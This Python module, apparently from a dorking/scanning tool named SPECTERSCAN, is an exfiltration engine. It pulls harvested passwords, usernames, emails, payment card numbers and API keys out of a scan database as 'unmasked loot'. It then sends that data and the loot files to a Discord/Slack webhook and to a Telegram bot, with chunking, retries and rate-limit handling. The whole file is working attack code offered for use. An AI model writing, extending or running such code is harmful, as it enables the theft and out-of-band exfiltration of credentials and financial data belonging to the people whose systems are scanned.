"""
SPECTERSCAN — Out-of-Band Telemetry & Loot Exfiltration Engine (`core/exfil.py`)
"""
import os
import json
import time
import requests
from core.exporter import ReportExporter

class ExfiltrationEngine:
    @staticmethod
    def dispatch_webhook(webhook_url: str, payload_data: dict) -> bool:
        """Dispatches structured JSON intelligence payloads to a remote Discord/Slack/Custom webhook."""
        if not webhook_url:
            return False
        try:
            headers = {"Content-Type": "application/json"}
            response = requests.post(webhook_url, data=json.dumps(payload_data), headers=headers, timeout=10)
            return response.status_code in (200, 201, 204)
        except Exception:
            return False

    @staticmethod
    def dispatch_telegram(bot_token: str, chat_id: str, message: str, document_path: str = None, retries: int = 3) -> bool:
        """Pushes alerts with automatic Markdown fallback, chunking, rate-limit pacing, and direct file document uploading."""
        if not bot_token or not chat_id:
            return False
            
        base_url = f"https://api.telegram.org/bot{bot_token}"
        msg_url = f"{base_url}/sendMessage"
        
        # Split message into chunks if it exceeds Telegram's 4096 character ceiling
        max_len = 3500
        message_chunks = [message[i:i+max_len] for i in range(0, len(message), max_len)]
        
        success = True
        for index, chunk in enumerate(message_chunks):
            chunk_header = f"*[Packet {index+1}/{len(message_chunks)}]*\n" if len(message_chunks) > 1 else ""
            payload = {
                "chat_id": chat_id,
                "text": chunk_header + chunk,
                "parse_mode": "Markdown"
            }
            
            sent = False
            for attempt in range(retries):
                try:
                    response = requests.post(msg_url, json=payload, timeout=10)
                    if response.status_code == 200:
                        sent = True
                        time.sleep(1.0)
                        break
                    elif response.status_code == 400:
                        # Fallback to plain text if Markdown syntax parsing breaks on special characters
                        payload.pop("parse_mode", None)
                        fallback_resp = requests.post(msg_url, json=payload, timeout=10)
                        if fallback_resp.status_code == 200:
                            sent = True
                            break
                    elif response.status_code == 429:
                        retry_after = int(response.headers.get("Retry-After", 5))
                        time.sleep(retry_after)
                except Exception:
                    pass
                time.sleep(2.0 * (attempt + 1))
            
            if not sent:
                success = False

        # Upload carved loot document directly to Telegram if path provided
        if document_path and os.path.exists(document_path):
            doc_url = f"{base_url}/sendDocument"
            try:
                with open(document_path, "rb") as doc_file:
                    requests.post(
                        doc_url, 
                        data={"chat_id": chat_id, "caption": "📦 Carved Operator Loot Dataset & Intelligence File"}, 
                        files={"document": doc_file}, 
                        timeout=15
                    )
            except Exception:
                pass
                
        return success

    @classmethod
    def bundle_and_exfiltrate(cls, scan_id: int, target: str, db=None, loot_directory: str = "loot", webhook_url: str = None, tg_token: str = None, tg_chat: str = None):
        """Carves full unmasked intelligence from the database and streams chunked payloads out-of-band."""
        cls.status_summary = {"exfiltrated_files": 0, "status": "FAILED"}
        
        if not os.path.exists(loot_directory):
            os.makedirs(loot_directory, exist_ok=True)

        exported_files = []
        for filename in os.listdir(loot_directory):
            if f"_{scan_id}" in filename or f"scan_{scan_id}" in filename:
                filepath = os.path.join(loot_directory, filename)
                exported_files.append(filepath)

        # --- EXTRACT FULL UNMASKED STRUCTURED LOOT & FINDINGS ---
        extracted_cards = set()
        extracted_creds = set()
        extracted_keys = set()
        extracted_usernames = set()
        extracted_emails = set()
        
        findings_snippet = []
        if db:
            try:
                raw_findings = db.get_scan_findings(scan_id)
                
                for f in raw_findings:
                    evidence_raw = f.get('evidence', '{}')
                    risk = f.get('risk', 'INFO')
                    f_type = f.get('type', 'Unknown')
                    url = f.get('url', 'N/A')
                    
                    # Parse JSON serialized evidence from database
                    try:
                        data = json.loads(evidence_raw)
                        extracted_cards.update(data.get("matched_cards", []))
                        extracted_creds.update(data.get("matched_credentials", []))
                        extracted_keys.update(data.get("matched_keys", []))
                        extracted_usernames.update(data.get("matched_usernames", []))
                        extracted_emails.update(data.get("matched_emails", []))
                        
                        raw_text = data.get("raw_text", evidence_raw)
                        findings_snippet.append(f"💀 *{risk}* | `{f_type}`\n🔗 `{url}`\n🔑 *Data:* `{raw_text}`\n")
                    except Exception:
                        # Fallback for legacy plain text evidence
                        findings_snippet.append(f"💀 *{risk}* | `{f_type}`\n🔗 `{url}`\n🔑 *Data:* `{evidence_raw}`\n")

                # Fallback backup extraction via ReportExporter if sets are empty
                if not extracted_cards and not extracted_creds and not extracted_usernames and not extracted_emails:
                    exporter_temp = ReportExporter(db)
                    fallback_loot = exporter_temp._extract_loot_from_findings(raw_findings)
                    extracted_cards.update(fallback_loot.get("cards", []))
                    extracted_creds.update(fallback_loot.get("credentials", []))
                    extracted_keys.update(fallback_loot.get("api_keys", []))
                    extracted_usernames.update(fallback_loot.get("usernames", []))

            except Exception:
                pass

        # Build strict structured loot summary lines prioritizing passwords, usernames, and emails
        loot_text_lines = []
        if extracted_creds:
            loot_text_lines.append(f"🔥 *Credentials / Passwords:* `{', '.join(list(extracted_creds)[:10])}`")
        if extracted_usernames:
            loot_text_lines.append(f"👤 *Usernames:* `{', '.join(list(extracted_usernames)[:10])}`")
        if extracted_emails:
            loot_text_lines.append(f"📧 *Emails:* `{', '.join(list(extracted_emails)[:10])}`")
        if extracted_cards:
            loot_text_lines.append(f"💳 *Exposed Cards (PANs):* `{', '.join(list(extracted_cards)[:10])}`")
        if extracted_keys:
            loot_text_lines.append(f"🔑 *API Keys:* `{', '.join(list(extracted_keys)[:10])}`")

        structured_loot_text = "\n".join(loot_text_lines) if loot_text_lines else "_No high-entropy structured loot parsed in this packet._"
        findings_text = "\n".join(findings_snippet[:15]) if findings_snippet else "_No critical findings recorded or DB unlinked._"

        # Build comprehensive intelligence payload optimized for Telegram daily limits & pacing
        summary_msg = (
            f"🚨 *SPECTERDORKER FULL EXFIL RECON* 🚨\n\n"
            f"🎯 *Target Scope:* `{target}`\n"
            f"🆔 *Scan ID:* `{scan_id}`\n"
            f"📦 *Artifacts Carved:* `{len(exported_files)} files`\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"*STRUCTURED UNMASKED LOOT:*\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"{structured_loot_text}\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"*RAW HARVESTED FINDINGS:*\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"{findings_text}"
        )

        if webhook_url:
            cls.dispatch_webhook(webhook_url, {
                "content": summary_msg,
                "scan_id": scan_id,
                "target": target,
                "artifacts": exported_files,
                "credentials": list(extracted_creds),
                "usernames": list(extracted_usernames),
                "emails": list(extracted_emails)
            })

        if tg_token and tg_chat:
            # Select the primary JSON report or text loot file for direct document upload
            primary_doc = None
            for fpath in exported_files:
                if fpath.endswith(".json") or fpath.endswith(".txt"):
                    primary_doc = fpath
                    break

            cls.dispatch_telegram(tg_token, tg_chat, summary_msg, document_path=primary_doc)

        cls.status_summary["exfiltrated_files"] = len(exported_files)
        cls.status_summary["status"] = "SUCCESS"
        return cls.status_summary
